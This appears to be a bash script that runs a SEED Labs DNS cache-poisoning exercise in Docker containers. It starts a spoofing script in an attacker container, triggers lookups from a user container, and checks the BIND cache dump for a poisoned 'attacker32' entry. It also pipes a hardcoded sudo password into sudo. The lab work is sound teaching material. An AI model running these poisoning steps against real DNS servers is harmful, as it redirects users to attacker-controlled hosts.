#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c seed-attacker pkill -f attack
c seed-attacker pkill -f spoof_dns_task
sleep 1
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
echo "IFACE=$IFACE"
sed -i "s/br-xxxxxxxxxxxx/$IFACE/" /home/seed/lab13/remote/volumes/spoof_dns_task3.py
grep -h IFACE /home/seed/lab13/remote/volumes/spoof_dns_task3.py
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short
printf 'dees\n' | $D docker exec -d seed-attacker python3 /volumes/spoof_dns_task3.py
sleep 2
c seed-attacker pgrep -af spoof_dns_task3
echo "--- trigger"
c user-10.9.0.5 dig www.example.com +short
sleep 1
c user-10.9.0.5 dig abc.example.com +short
echo "--- cache"
c local-dns-server-10.9.0.53 rndc dumpdb -cache
c local-dns-server-10.9.0.53 grep -n "attacker32" /var/cache/bind/dump.db | head -3
c seed-attacker pkill -f spoof_dns_task3
echo "=== DONE"